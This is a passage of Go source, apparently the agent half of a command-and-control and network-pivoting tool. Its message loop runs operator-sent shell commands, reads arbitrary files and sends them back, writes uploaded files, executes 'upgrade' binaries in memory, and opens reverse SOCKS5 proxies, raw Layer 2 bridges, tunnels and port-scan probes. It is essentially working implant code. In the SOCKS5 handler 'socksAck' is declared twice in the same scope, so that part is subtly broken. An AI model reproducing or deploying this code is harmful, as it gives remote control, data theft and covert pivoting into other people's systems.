					fmt.Fprintf(os.Stderr, "[!] Bad route remove: %v\n", err)
					continue
				}
				delete(activeRoutes, route.CIDR)
				fmt.Printf("[*] Route removed: %s\n", route.CIDR)

			case protocol.MsgTunnelClose:
				tunnelID, err := protocol.DecodeTunnelClose(msg)
				if err != nil {
					fmt.Fprintf(os.Stderr, "[!] Bad tunnel close: %v\n", err)
					continue
				}
				if t, ok := activeTunnels[tunnelID]; ok {
					t.Stop()
					delete(activeTunnels, tunnelID)
					fmt.Printf("[*] Tunnel closed: %s\n", tunnelID)
				} else if l, ok := activeListeners[tunnelID]; ok {
					l.Close()
					delete(activeListeners, tunnelID)
					fmt.Printf("[*] Remote tunnel closed: %s\n", tunnelID)
				} else {
					fmt.Printf("[*] Tunnel close (unknown ID): %s\n", tunnelID)
				}

			case protocol.MsgListenerRequest:
				req, err := protocol.DecodeListenerRequest(msg)
				if err != nil {
					fmt.Fprintf(os.Stderr, "[!] Bad listener request: %v\n", err)
					continue
				}
				fmt.Printf("[*] Listener request: %s -> %s\n",
					req.ListenAddr, req.ForwardAddr)

				network := "tcp"
				if !strings.Contains(req.ListenAddr, "[") {
					network = "tcp4"
				}
				ln, listenErr := net.Listen(network, req.ListenAddr)
				if listenErr == nil {
					ln = transport.WrapListener(ln)
				}
				ackPayload := &protocol.ListenerAckPayload{ID: req.ID}
				if listenErr != nil {
					ackPayload.Error = listenErr.Error()
				} else {
					ackPayload.BoundAddr = ln.Addr().String()
					activeListeners[req.ID] = ln
					go acceptAndRelay(ctx, ln, req.ForwardAddr)
				}
				ackMsg, encErr := protocol.EncodeListenerAck(ackPayload)
				if encErr != nil {
					fmt.Fprintf(os.Stderr, "[!] Encode listener ack: %v\n", encErr)
					continue
				}
				_ = writeCtrl(ctrl, &ctrlMu, ackMsg)

			case protocol.MsgTunStart:
				fmt.Println("[*] TUN start requested by server")
				if tunCancel != nil {
					tunCancel()
					tunCancel = nil
				}
				ackMsg, encErr := protocol.EncodeTunStartAck(&protocol.TunStartAckPayload{})
				if encErr != nil {
					fmt.Fprintf(os.Stderr, "[!] Encode TUN start ack: %v\n", encErr)
					continue
				}
				_ = writeCtrl(ctrl, &ctrlMu, ackMsg)
				// tunCancel is a sentinel: TUN connections are handled per-connection
				// by acceptProxyStreams -> handleTUNConnStream, not by a single relay.
				// Cancelling this context signals MsgTunStop without affecting active streams
				// (the server stops opening new StreamTUNConn streams on StopTun).
				tunCtx, cancel := context.WithCancel(ctx)
				_ = tunCtx
				tunCancel = cancel
				fmt.Println("[*] TUN mode active")

			case protocol.MsgTunStop:
				fmt.Println("[*] TUN stop requested")
				if tunCancel != nil {
					tunCancel()
					tunCancel = nil
				}
				fmt.Println("[*] TUN mode stopped")

			case protocol.MsgTapStart:
				fmt.Println("[*] TAP start requested by server")
				if tapCloseDone != nil {
					<-tapCloseDone
					tapCloseDone = nil
				}
				// Use operator-specified interface if provided, else auto-detect.
				tapPayload, _ := protocol.DecodeTapStart(msg)
				var ifName string
				var ifErr error
				if tapPayload != nil && tapPayload.Interface != "" {
					ifName = tapPayload.Interface
				} else {
					ifName, ifErr = tun.DefaultInterface()
				}
				if ifErr != nil {
					ackPayload := &protocol.TapStartAckPayload{Error: ifErr.Error()}
					ackMsg, _ := protocol.EncodeTapStartAck(ackPayload)
					_ = writeCtrl(ctrl, &ctrlMu, ackMsg)
					continue
				}
				// Open raw socket for Layer 2 Ethernet frame capture.
				rawSock, rawErr := tun.NewRawSocket(ifName, serverIP)
				if rawErr != nil {
					ackPayload := &protocol.TapStartAckPayload{Error: rawErr.Error()}
					ackMsg, _ := protocol.EncodeTapStartAck(ackPayload)
					_ = writeCtrl(ctrl, &ctrlMu, ackMsg)
					continue
				}
				ackPayload := &protocol.TapStartAckPayload{Interface: ifName}
				ackMsg, encErr := protocol.EncodeTapStartAck(ackPayload)
				if encErr != nil {
					rawSock.Close()
					fmt.Fprintf(os.Stderr, "[!] Encode TAP start ack: %v\n", encErr)
					continue
				}
				_ = writeCtrl(ctrl, &ctrlMu, ackMsg)
				dataStream, streamErr := sess.Open()
				if streamErr != nil {
					rawSock.Close()
					fmt.Fprintf(os.Stderr, "[!] TAP data stream failed: %v\n", streamErr)
					// Notify server so it doesn't stay stuck waiting for a stream that will never arrive.
					_ = writeCtrl(ctrl, &ctrlMu, protocol.EncodeTapStop())
					continue
				}
				if _, writeErr := dataStream.Write([]byte{byte(protocol.StreamTAP)}); writeErr != nil {
					dataStream.Close()
					rawSock.Close()
					fmt.Fprintf(os.Stderr, "[!] TAP stream type write failed: %v\n", writeErr)
					continue
				}
				tapRawSock = rawSock
				tapStream = dataStream
				tapCtx, cancel := context.WithCancel(ctx)
				tapCancel = cancel
				done := make(chan struct{})
				tapCloseDone = done
				go func() {
					defer close(done)
					tapRawRelay(tapCtx, dataStream, rawSock)
				}()
				fmt.Printf("[*] TAP mode active on %s (Layer 2 bridging)\n", ifName)
				if tapPayload != nil {
					for _, m := range tapPayload.RelayPorts {
						fwdPort := m.Forward
						if fwdPort == 0 {
							fwdPort = m.Listen
						}
						ln, lnErr := net.Listen("tcp4", fmt.Sprintf("0.0.0.0:%d", m.Listen))
						if lnErr != nil {
							fmt.Fprintf(os.Stderr, "[!] TAP relay_ports: listen :%d: %v\n", m.Listen, lnErr)
							continue
						}
						fmt.Printf("[*] TAP relay: 0.0.0.0:%d -> operator:127.0.0.1:%d\n", m.Listen, fwdPort)
						go remoteTunnelAcceptLoop(tapCtx, ln, sess, fmt.Sprintf("127.0.0.1:%d", fwdPort))
					}
				}

			case protocol.MsgTapStop:
				fmt.Println("[*] TAP stop requested")
				if tapCancel != nil {
					tapCancel()
					tapCancel = nil
				}
				if tapStream != nil {
					tapStream.Close()
					tapStream = nil
				}
				if tapRawSock != nil {
					tapRawSock.Close()
					tapRawSock = nil
				}
				// Wait for the relay goroutine to exit before clearing the channel.
				// Without this, a rapid stop→start cycle can start a new relay while
				// the old one is still running against the already-closed resources.
				if tapCloseDone != nil {
					<-tapCloseDone
					tapCloseDone = nil
				}
				fmt.Println("[*] TAP mode stopped")

			case protocol.MsgExecRequest:
				req, err := protocol.DecodeExecRequest(msg)
				if err != nil {
					fmt.Fprintf(os.Stderr, "[!] Bad exec request: %v\n", err)
					continue
				}
				fmt.Printf("[*] Exec request: %s\n", req.Command)
				go func(id, command string) {
					defer func() {
						if r := recover(); r != nil {
							fmt.Fprintf(os.Stderr, "[!] Panic in exec handler: %v\n", r)
						}
					}()
					resp := &protocol.ExecResponsePayload{ID: id}
					var cmd *exec.Cmd
					if runtime.GOOS == "windows" {
						cmd = exec.Command("cmd", "/C", command)
					} else {
						cmd = exec.Command("sh", "-c", command)
					}
					out, execErr := cmd.CombinedOutput()
					resp.Output = strings.TrimRight(string(out), "\r\n")
					if execErr != nil {
						resp.Error = execErr.Error()
					}
					respMsg, encErr := protocol.EncodeExecResponse(resp)
					if encErr != nil {
						fmt.Fprintf(os.Stderr, "[!] Encode exec response: %v\n", encErr)
						return
					}
					_ = writeCtrl(ctrl, &ctrlMu, respMsg)
				}(req.ID, req.Command)

			case protocol.MsgFileDownloadRequest:
				req, err := protocol.DecodeFileDownloadRequest(msg)
				if err != nil {
					fmt.Fprintf(os.Stderr, "[!] Bad file download request: %v\n", err)
					continue
				}
				fmt.Printf("[*] File download request: %s\n", req.FilePath)
				go func(id, filePath string) {
					defer func() {
						if r := recover(); r != nil {
							fmt.Fprintf(os.Stderr, "[!] Panic in file download handler: %v\n", r)
						}
					}()
					resp := &protocol.FileDownloadResponsePayload{ID: id}
					data, readErr := os.ReadFile(filePath)
					if readErr != nil {
						resp.Error = readErr.Error()
					} else {
						resp.FileName = filepath.Base(filePath)
						resp.Data = data
						resp.Size = int64(len(data))
					}
					respMsg, encErr := protocol.EncodeFileDownloadResponse(resp)
					if encErr != nil {
						fmt.Fprintf(os.Stderr, "[!] Encode file download response: %v\n", encErr)
						return
					}
					_ = writeCtrl(ctrl, &ctrlMu, respMsg)
				}(req.ID, req.FilePath)

			case protocol.MsgFileUploadRequest:
				req, err := protocol.DecodeFileUploadRequest(msg)
				if err != nil {
					fmt.Fprintf(os.Stderr, "[!] Bad file upload request: %v\n", err)
					continue
				}
				fmt.Printf("[*] File upload request: %s\n", req.FilePath)
				go func(id, filePath string, data []byte) {
					defer func() {
						if r := recover(); r != nil {
							fmt.Fprintf(os.Stderr, "[!] Panic in file upload handler: %v\n", r)
						}
					}()
					resp := &protocol.FileUploadResponsePayload{ID: id}
					writeErr := os.WriteFile(filePath, data, 0644)
					if writeErr != nil {
						resp.Error = writeErr.Error()
					} else {
						resp.Size = int64(len(data))
					}
					respMsg, encErr := protocol.EncodeFileUploadResponse(resp)
					if encErr != nil {
						fmt.Fprintf(os.Stderr, "[!] Encode file upload response: %v\n", encErr)
						return
					}
					_ = writeCtrl(ctrl, &ctrlMu, respMsg)
				}(req.ID, req.FilePath, req.Data)

			// --- Chunked Upload Protocol (server -> agent) ---
			case protocol.MsgFileUploadStart:
				startReq, err := protocol.DecodeFileUploadStart(msg)
				if err != nil {
					fmt.Fprintf(os.Stderr, "[!] Bad file upload start: %v\n", err)
					continue
				}
				fmt.Printf("[*] Chunked upload start: %s (%d bytes)\n", startReq.FilePath, startReq.TotalSize)
				// Create/truncate the target file
				f, openErr := os.Create(startReq.FilePath)
				if openErr != nil {
					// Send error response
					errResp := &protocol.FileUploadCompletePayload{ID: startReq.ID, Error: openErr.Error()}
					errMsg, _ := protocol.EncodeFileUploadComplete(errResp)
					_ = writeCtrl(ctrl, &ctrlMu, errMsg)
					continue
				}
				chunkedMu.Lock()
				chunkedUploads[startReq.ID] = &chunkedUploadState{
					filePath:  startReq.FilePath,
					file:      f,
					totalSize: startReq.TotalSize,
					received:  0,
				}
				chunkedMu.Unlock()

			case protocol.MsgFileUploadChunk:
				chunkReq, err := protocol.DecodeFileUploadChunk(msg)
				if err != nil {
					fmt.Fprintf(os.Stderr, "[!] Bad file upload chunk: %v\n", err)
					continue
				}
				chunkedMu.Lock()
				state, ok := chunkedUploads[chunkReq.ID]
				if !ok {
					chunkedMu.Unlock()
					fmt.Fprintf(os.Stderr, "[!] Chunk for unknown upload ID: %s\n", chunkReq.ID)
					continue
				}
				// Write chunk data to file
				n, writeErr := state.file.Write(chunkReq.Data)
				state.received += int64(n)
				chunkedMu.Unlock()

				if writeErr != nil {
					fmt.Fprintf(os.Stderr, "[!] Chunk write error: %v\n", writeErr)
				}
				// Send ACK for this chunk
				ackResp := &protocol.FileUploadChunkAckPayload{ID: chunkReq.ID, ChunkIdx: chunkReq.ChunkIdx}
				ackMsg, _ := protocol.EncodeFileUploadChunkAck(ackResp)
				_ = writeCtrl(ctrl, &ctrlMu, ackMsg)

			case protocol.MsgFileUploadComplete:
				completeReq, err := protocol.DecodeFileUploadComplete(msg)
				if err != nil {
					fmt.Fprintf(os.Stderr, "[!] Bad file upload complete: %v\n", err)
					continue
				}
				chunkedMu.Lock()
				state, ok := chunkedUploads[completeReq.ID]
				if !ok {
					chunkedMu.Unlock()
					fmt.Fprintf(os.Stderr, "[!] Complete for unknown upload ID: %s\n", completeReq.ID)
					// Send error response
					errResp := &protocol.FileUploadCompletePayload{ID: completeReq.ID, Error: "unknown upload ID"}
					errMsg, _ := protocol.EncodeFileUploadComplete(errResp)
					_ = writeCtrl(ctrl, &ctrlMu, errMsg)
					continue
				}
				// Close the file
				closeErr := state.file.Close()
				delete(chunkedUploads, completeReq.ID)
				chunkedMu.Unlock()

				if closeErr != nil {
					fmt.Fprintf(os.Stderr, "[!] File close error: %v\n", closeErr)
					errResp := &protocol.FileUploadCompletePayload{ID: completeReq.ID, Error: closeErr.Error()}
					errMsg, _ := protocol.EncodeFileUploadComplete(errResp)
					_ = writeCtrl(ctrl, &ctrlMu, errMsg)
					continue
				}
				fmt.Printf("[*] Chunked upload complete: %s (%d bytes)\n", state.filePath, state.received)
				// Send success response
				succResp := &protocol.FileUploadCompletePayload{ID: completeReq.ID, Size: state.received}
				succMsg, _ := protocol.EncodeFileUploadComplete(succResp)
				_ = writeCtrl(ctrl, &ctrlMu, succMsg)

			case protocol.MsgSleep:
				sp, err := protocol.DecodeSleep(msg)
				if err != nil {
					fmt.Fprintf(os.Stderr, "[!] Bad sleep: %v\n", err)
					continue
				}
				dur := time.Duration(sp.Seconds) * time.Second
				return &sleepError{duration: dur}

			case protocol.MsgDie:
				if err := protocol.DecodeDie(msg); err != nil {
					fmt.Fprintf(os.Stderr, "[!] Bad die: %v\n", err)
					continue
				}
				fmt.Fprintf(os.Stderr, "[!] Server terminated session — exiting\n")
				return &dieError{}

			case protocol.MsgUpgrade:
				up, err := protocol.DecodeUpgrade(msg)
				if err != nil {
					ack, _ := protocol.EncodeUpgradeAck("decode: " + err.Error())
					_ = writeCtrl(ctrl, &ctrlMu, ack)
					continue
				}
				// Verify Ed25519 signature against pinned public key.
				if err := protocol.VerifyUpgradeSignature(up, upgradePubKey); err != nil {
					ack, _ := protocol.EncodeUpgradeAck("signature: " + err.Error())
					_ = writeCtrl(ctrl, &ctrlMu, ack)
					return fmt.Errorf("upgrade signature verification failed: %w", err)
				}
				ack, _ := protocol.EncodeUpgradeAck("")
				_ = writeCtrl(ctrl, &ctrlMu, ack)

				// Optional: wait a moment for the ack to flush, though Close helps
				ctrl.Close()

				if execErr := sys.MemExec(up.Binary, up.Args); execErr != nil {
					return fmt.Errorf("upgrade exec: %w", execErr)
				}
				return nil

			case protocol.MsgError:
				errStr, _ := protocol.DecodeError(msg)
				return fmt.Errorf("server error: %s", errStr)

			case protocol.MsgSOCKS5Start, protocol.MsgSOCKS5StartAuth:
				socksPayload, decErr := protocol.DecodeSOCKS5Start(msg)
				if decErr != nil {
					fmt.Fprintf(os.Stderr, "[!] Bad SOCKS5 start: %v\n", decErr)
					continue
				}
				listenAddr := socksPayload.ListenAddr
				if listenAddr == "" {
					listenAddr = "127.0.0.1:1080"
				}
				fmt.Printf("[*] Reverse SOCKS5 start requested on %s\n", listenAddr)
				socksAck := &protocol.SOCKS5StartAckPayload{
					SessionID:  socksPayload.SessionID,
					ListenAddr: listenAddr,
				}
				if msg.Type == protocol.MsgSOCKS5Start && (socksPayload.Username != "" || socksPayload.Password != "") {
					socksAck.Error = "authenticated reverse SOCKS5 requests require the authenticated message type"
				} else if msg.Type == protocol.MsgSOCKS5StartAuth && (socksPayload.Username == "" || socksPayload.Password == "") {
					socksAck.Error = "authenticated reverse SOCKS5 requests require username and password"
				} else if validateErr := proxy.ValidateSOCKS5ListenAuth(listenAddr, socksPayload.Username, socksPayload.Password); validateErr != nil {
					socksAck.Error = validateErr.Error()
				}

				if socksAck.Error != "" {
					socksAckMsg, encErr := protocol.EncodeSOCKS5StartAck(socksAck)
					if encErr != nil {
						fmt.Fprintf(os.Stderr, "[!] Encode SOCKS5 start ack: %v\n", encErr)
						continue
					}
					_ = writeCtrl(ctrl, &ctrlMu, socksAckMsg)
					continue
				}

				// Stop any pre-existing server before starting fresh.
				if cancel, ok := activeSocksCancel[reverseSOCKS5Key]; ok {
					cancel()
					delete(activeSocksCancel, reverseSOCKS5Key)
				}
				if ln, ok := activeListeners[reverseSOCKS5Key]; ok {
					ln.Close()
					delete(activeListeners, reverseSOCKS5Key)
				}

				socksAck := &protocol.SOCKS5StartAckPayload{
					SessionID:  socksPayload.SessionID,
					ListenAddr: listenAddr,
					RequestID:  socksPayload.RequestID,
				}

				// Build a full RFC-compliant SOCKS5 server using the proxy package.
				// TCP CONNECT is routed via NewReverseSessionDialer (0x05 stream prefix).
				// UDP ASSOCIATE is routed via ReverseUDPRelayViaSession (0x07 stream prefix).
				// Both open fresh yamux streams back to the operator for each connection,
				// so the operator dials the final target from its own network.
				socksCfg := proxy.DefaultConfig()
				socksCfg.ListenAddr = listenAddr
				socksCfg.Username = socksPayload.Username
				socksCfg.Password = socksPayload.Password
				socksCfg.Dialer = proxy.NewReverseSessionDialer(sess)
				socksCfg.UDPRelay = func(target string, payload []byte) ([]byte, error) {
					return proxy.ReverseUDPRelayViaSession(sess, target, payload, 5*time.Second)
				}
				socksSrv := proxy.NewSOCKS5WithConfig(socksCfg)

				socksCtx, socksCancel := context.WithCancel(ctx)
				activeSocksCancel[reverseSOCKS5Key] = socksCancel

				// Start the server in a goroutine; capture the actual bound address
				// before confirming to the operator so the ack is accurate.
				// We do this by pre-binding the listener here so we know the port
				// immediately, then handing it to the server.
				listenNetwork := "tcp4"
				if strings.Contains(listenAddr, "[") {
					listenNetwork = "tcp6"
				}
				socksLn, socksErr := net.Listen(listenNetwork, listenAddr)
				if socksErr != nil {
					socksCancel()
					delete(activeSocksCancel, reverseSOCKS5Key)
					socksAck.Error = socksErr.Error()
					fmt.Fprintf(os.Stderr, "[!] Reverse SOCKS5 listen failed: %v\n", socksErr)
				} else {
					boundAddr := socksLn.Addr().String()
					socksAck.ListenAddr = boundAddr
					socksLn = transport.WrapListener(socksLn)
					// Track the listener so MsgSOCKS5Stop can close it, which
					// causes StartWithContext to return and the goroutine to exit.
					activeListeners[reverseSOCKS5Key] = socksLn
					fmt.Printf("[+] Reverse SOCKS5 listening on %s\n", boundAddr)
					go func() {
						// Inject the pre-bound listener via the config so we don't
						// race between accept and the ack send.
						socksCfg.ListenAddr = boundAddr
						if err := socksSrv.StartWithListenerAndContext(socksCtx, socksLn); err != nil {
							if socksCtx.Err() == nil {
								fmt.Fprintf(os.Stderr, "[!] Reverse SOCKS5 server error: %v\n", err)
							}
						}
					}()
				}

				socksAckMsg, encErr := protocol.EncodeSOCKS5StartAck(socksAck)
				if encErr != nil {
					fmt.Fprintf(os.Stderr, "[!] Encode SOCKS5 start ack: %v\n", encErr)
					continue
				}
				_ = writeCtrl(ctrl, &ctrlMu, socksAckMsg)

			case protocol.MsgSOCKS5Stop:
				fmt.Println("[*] Reverse SOCKS5 stop requested by server")
				if cancel, ok := activeSocksCancel[reverseSOCKS5Key]; ok {
					cancel()
					delete(activeSocksCancel, reverseSOCKS5Key)
				}
				if ln, ok := activeListeners[reverseSOCKS5Key]; ok {
					ln.Close()
					delete(activeListeners, reverseSOCKS5Key)
					fmt.Println("[+] Reverse SOCKS5 stopped")
				}
				stopAck := &protocol.SOCKS5StopAckPayload{}
				stopAckMsg, encErr := protocol.EncodeSOCKS5StopAck(stopAck)
				if encErr != nil {
					fmt.Fprintf(os.Stderr, "[!] Encode SOCKS5 stop ack: %v\n", encErr)
					continue
				}
				_ = writeCtrl(ctrl, &ctrlMu, stopAckMsg)

			default:
				fmt.Fprintf(os.Stderr, "[!] Unknown message type: %s\n", msg.Type)
			}
		}
	}
}

func acceptAndRelay(ctx context.Context, ln net.Listener, forwardAddr string) {
	go func() {
		<-ctx.Done()
		ln.Close()
	}()
	for {
		conn, err := ln.Accept()
		if err != nil {
			if ctx.Err() != nil || errors.Is(err, net.ErrClosed) {
				return
			}
			continue
		}
		go func(c net.Conn) {
			defer c.Close()
			relay.TuneConn(c)
			network := "tcp"
			if !strings.Contains(forwardAddr, "[") {
				network = "tcp4"
			}
			remote, err := net.DialTimeout(network, forwardAddr, 10*time.Second)
			if err != nil {
				return
			}
			defer remote.Close()
			relay.TuneConn(remote)
			done := make(chan struct{}, 2)
			go func() {
				relay.CopyBuffered(remote, c)
				if tc, ok := remote.(*net.TCPConn); ok {
					tc.CloseWrite()
				}
				done <- struct{}{}
			}()
			go func() {
				relay.CopyBuffered(c, remote)
				if tc, ok := c.(*net.TCPConn); ok {
					tc.CloseWrite()
				}
				done <- struct{}{}
			}()
			<-done
			time.Sleep(50 * time.Millisecond)
			c.Close()
			remote.Close()
			<-done
		}(conn)
	}
}

func getLocalIPs() []string {
	addrs, err := net.InterfaceAddrs()
	if err != nil {
		return nil
	}
	var ips []string
	for _, addr := range addrs {
		if ipnet, ok := addr.(*net.IPNet); ok && !ipnet.IP.IsLoopback() {
			if ip := ipnet.IP.To4(); ip != nil {
				ips = append(ips, ip.String())
			}
		}
	}
	return ips
}

func reconnectBackoff(attempt int) time.Duration {
	return transport.Backoff(time.Second, attempt-1)
}

// handleTUNConnStream handles a StreamTUNConn yamux stream opened by the server.
// It reads a TUNConnectRequest, dials the target, sends a TUNConnectResponse,
// and relays data bidirectionally. This is the per-connection relay that replaces
// the old single-stream raw-IP-packet model.
func handleTUNConnStream(ctx context.Context, stream net.Conn) {
	defer stream.Close()

	reqData, err := protocol.ReadRawPacket(stream)
	if err != nil {
		return
	}
	var req protocol.TUNConnectRequest
	if err := json.Unmarshal(reqData, &req); err != nil {
		protocol.PutPacketBuf(reqData)
		return
	}
	protocol.PutPacketBuf(reqData)

	if req.Proto == "icmp" {
		pkt, err := protocol.ReadRawPacket(stream)
		if err != nil {
			return
		}
		result := netstack.HandleICMPEcho(pkt)
		protocol.PutPacketBuf(pkt)
		if result != nil {
			_ = protocol.WriteRawPacket(stream, result.Reply)
			protocol.PutPacketBuf(result.Reply)
		} else {
			// Host unreachable: always send an empty reply so the server's
			// ReadRawPacket returns immediately instead of blocking for 10s,
			// consuming one of the 8 ICMP semaphore slots the entire time.
			_ = protocol.WriteRawPacket(stream, []byte{})
		}
		return
	}

	dialCtx, dialCancel := context.WithTimeout(ctx, 5*time.Second)
	target, dialErr := (&net.Dialer{}).DialContext(dialCtx, req.Proto, req.Addr)
	dialCancel()
	resp := protocol.TUNConnectResponse{}
	if dialErr != nil {
		resp.Error = dialErr.Error()
		if data, mErr := json.Marshal(resp); mErr == nil {
			_ = protocol.WriteRawPacket(stream, data)
		}
		return
	}
	defer target.Close()
	relay.TuneConn(target)

	data, mErr := json.Marshal(resp)
	if mErr != nil {
		return
	}
	if err := protocol.WriteRawPacket(stream, data); err != nil {
		return
	}

	// Wrap UDP stream to preserve datagram boundaries (must match server-side UDPFramedConn wrap).
	var relayStream net.Conn = stream
	if req.Proto == "udp4" || req.Proto == "udp" {
		relayStream = relay.NewUDPFramedConn(stream)
	}

	done := make(chan struct{}, 2)
	go func() {
		defer func() { done <- struct{}{} }()
		relay.CopyBuffered(target, relayStream)
		if tc, ok := target.(interface{ CloseWrite() error }); ok {
			tc.CloseWrite()
		}
	}()
	go func() {
		defer func() { done <- struct{}{} }()
		relay.CopyBuffered(relayStream, target)
		if tc, ok := relayStream.(interface{ CloseWrite() error }); ok {
			tc.CloseWrite()
		}
	}()
	<-done
	time.Sleep(50 * time.Millisecond)
	target.Close()
	stream.Close()
	<-done
}

func tapRawRelay(ctx context.Context, stream net.Conn, rawSock *tun.RawSocket) {
	// tapWriteQueue decouples rawSock.Read from protocol.WriteRawPacket(stream).
	// If the yamux window fills (operator-side congestion), frames are dropped
	// rather than blocking the raw socket reader goroutine.
	const tapWriteQueueDepth = 512
	tapWriteQueue := make(chan []byte, tapWriteQueueDepth)

	var streamMu sync.Mutex
	injectDone := make(chan struct{})

	// Producer: reads Ethernet frames from the raw socket and enqueues them.
	go func() {
		defer close(injectDone)
		defer close(tapWriteQueue)
		buf := make([]byte, 65536) // large enough for jumbo frames (9014) and standard Ethernet (1518)
		for {
			n, err := rawSock.Read(buf)
			if err != nil {
				return
			}
			if n == 0 {
				continue
			}
			pkt := make([]byte, n)
			copy(pkt, buf[:n])
			select {
			case tapWriteQueue <- pkt:
			default:
				// Queue full — drop frame (L2 congestion, not fatal).
			}
		}
	}()

	// Consumer: drains the queue into the yamux stream.
	go func() {
		for pkt := range tapWriteQueue {
			streamMu.Lock()
			err := protocol.WriteRawPacket(stream, pkt)
			streamMu.Unlock()
			if err != nil {
				return
			}
		}
	}()

	// Stream→rawSock: read frames from the operator and inject via raw socket.
	for {
		select {
		case <-injectDone:
			return
		default:
		}
		frame, err := protocol.ReadRawPacket(stream)
		if err != nil {
			return
		}
		_, writeErr := rawSock.Write(frame)
		protocol.PutPacketBuf(frame)
		if writeErr != nil {
			// ENOBUFS is normal under kernel pressure; do not treat as fatal.
			if writeErr.Error() == "write: no buffer space available" {
				continue
			}
			return
		}
	}
}

func remoteTunnelAcceptLoop(ctx context.Context, ln net.Listener, sess *mux.Session, remoteAddr string) {
	defer func() {
		if r := recover(); r != nil {
			fmt.Fprintf(os.Stderr, "[!] Panic in remote tunnel accept loop: %v\n", r)
		}
	}()
	go func() {
		<-ctx.Done()
		ln.Close()
	}()
	for {
		conn, err := ln.Accept()
		if err != nil {
			if ctx.Err() != nil || errors.Is(err, net.ErrClosed) {
				return
			}
			continue
		}
		go remoteTunnelRelay(conn, sess, remoteAddr)
	}
}

func remoteTunnelRelay(conn net.Conn, sess *mux.Session, remoteAddr string) {
	defer conn.Close()
	relay.TuneConn(conn)
	stream, err := sess.Open()
	if err != nil {
		fmt.Fprintf(os.Stderr, "[!] Remote tunnel: failed to open yamux stream: %v\n", err)
		return
	}
	defer stream.Close()

	// Write stream type header: [0x02] [2-byte addr len BE] [addr bytes]
	addrBytes := []byte(remoteAddr)
	hdr := make([]byte, 3+len(addrBytes))
	hdr[0] = byte(protocol.StreamRemoteTunnel)
	binary.BigEndian.PutUint16(hdr[1:3], uint16(len(addrBytes)))
	copy(hdr[3:], addrBytes)
	if _, err := stream.Write(hdr); err != nil {
		fmt.Fprintf(os.Stderr, "[!] Remote tunnel: failed to write header: %v\n", err)
		return
	}

	// Bidirectional relay between incoming connection and yamux stream
	done := make(chan struct{}, 2)
	go func() {
		defer func() { done <- struct{}{} }()
		relay.CopyBuffered(stream, conn)
		if tc, ok := stream.(interface{ CloseWrite() error }); ok {
			tc.CloseWrite()
		} else {
			stream.Close()
		}
	}()
	go func() {
		defer func() { done <- struct{}{} }()
		relay.CopyBuffered(conn, stream)
		if tc, ok := conn.(interface{ CloseWrite() error }); ok {
			tc.CloseWrite()
		}
	}()
	<-done
	time.Sleep(50 * time.Millisecond)
	conn.Close()
	stream.Close()
	<-done

}

func agentRelayAcceptLoop(ctx context.Context, ln net.Listener, sess *mux.Session) {
	defer ln.Close()
	go func() {
		<-ctx.Done()
		ln.Close()
	}()
	for {
		conn, err := ln.Accept()
		if err != nil {
			if ctx.Err() != nil || errors.Is(err, net.ErrClosed) {
				return
			}
			continue
		}
		go agentRelayConn(ctx, conn, sess)
	}
}

func agentRelayConn(ctx context.Context, conn net.Conn, sess *mux.Session) {
	defer conn.Close()
	relay.TuneConn(conn)
	stream, err := sess.Open()
	if err != nil {
		fmt.Fprintf(os.Stderr, "[!] Agent relay: failed to open yamux stream: %v\n", err)
		return
	}
	defer stream.Close()

	// Write 1-byte stream type header: [StreamAgentRelay]
	if _, err := stream.Write([]byte{byte(protocol.StreamAgentRelay)}); err != nil {
		fmt.Fprintf(os.Stderr, "[!] Agent relay: failed to write stream header: %v\n", err)
		return
	}

	relay.Relay(ctx, conn, stream)
}


// acceptProxyStreams accepts server-initiated yamux streams for SOCKS5 proxy
// routing. Each stream carries a [2-byte addr len][addr] header followed by
// bidirectional TCP relay to the target.
func acceptProxyStreams(ctx context.Context, sess *mux.Session) {
	defer func() {
		if r := recover(); r != nil {
			fmt.Fprintf(os.Stderr, "[!] Panic in proxy stream acceptor: %v\n", r)
		}
	}()
	for {
		stream, err := sess.Accept()
		if err != nil {
			if ctx.Err() != nil {
				return
			}
			if errors.Is(err, yamux.ErrConnectionWriteTimeout) {
				continue
			}
			return
		}
		go handleProxyStream(ctx, stream)
	}
}

func handleProxyStream(ctx context.Context, stream net.Conn) {
	typeBuf := make([]byte, 1)
	if _, err := io.ReadFull(stream, typeBuf); err != nil {
		stream.Close()
		return
	}

	switch typeBuf[0] {
	case protocol.ProxyTCP:
		handleProxyStreamTCP(stream)
	case protocol.ProxyUDP:
		handleProxyStreamUDP(stream)
	case protocol.ProxyScan:
		handleProxyStreamScan(stream)
	case protocol.StreamTUNConn:
		handleTUNConnStream(ctx, stream)
	default:
		stream.Close()
	}
}

func handleProxyStreamTCP(stream net.Conn) {
	lenBuf := make([]byte, 2)
	if _, err := io.ReadFull(stream, lenBuf); err != nil {
		stream.Close()
		return
	}
	addrLen := binary.BigEndian.Uint16(lenBuf)
	if addrLen == 0 || addrLen > 512 {
		stream.Close()
		return
	}
	addrBuf := make([]byte, addrLen)
	if _, err := io.ReadFull(stream, addrBuf); err != nil {
		stream.Close()
		return
	}
	target := string(addrBuf)

	network := "tcp"
	if !strings.Contains(target, "[") {
		network = "tcp4"
	}
	conn, err := net.DialTimeout(network, target, 10*time.Second)
	if err != nil {
		// Closing without writing causes io.ReadFull to return EOF on the server
		// side, which the session dialer treats as a dial failure. The SOCKS5
		// server then sends REP_HOST_UNREACHABLE to the client instead of success.
		stream.Close()
		return
	}
	defer conn.Close()
	relay.TuneConn(conn)

	// Signal successful dial to the operator-side session dialer. Without this
	// ack the server would have already sent RepSucceeded to the SOCKS5 client
	// before knowing whether the agent reached the target.
	if _, err := stream.Write([]byte{0x01}); err != nil {
		conn.Close()
		stream.Close()
		return
	}

	done := make(chan struct{}, 2)
	go func() {
		defer func() { done <- struct{}{} }()
		relay.CopyBuffered(conn, stream)
		if tc, ok := conn.(interface{ CloseWrite() error }); ok {
			tc.CloseWrite()
		}
	}()
	go func() {
		defer func() { done <- struct{}{} }()
		relay.CopyBuffered(stream, conn)
		if tc, ok := stream.(interface{ CloseWrite() error }); ok {
			tc.CloseWrite()
		} else {
			stream.Close()
		}
	}()
	<-done
	time.Sleep(50 * time.Millisecond)
	conn.Close()
	stream.Close()
	<-done

}

// handleProxyStreamScan handles scan-probe streams (type 0x04).
// It dials the target and sends a 1-byte ACK (0x01) on success so the
// operator-side scanner knows the port is genuinely open. On failure it
// closes the stream immediately (EOF = port closed/filtered).
// After the ACK, it relays bidirectionally like a normal TCP stream.
func handleProxyStreamScan(stream net.Conn) {
	lenBuf := make([]byte, 2)
	if _, err := io.ReadFull(stream, lenBuf); err != nil {
		stream.Close()
		return
	}
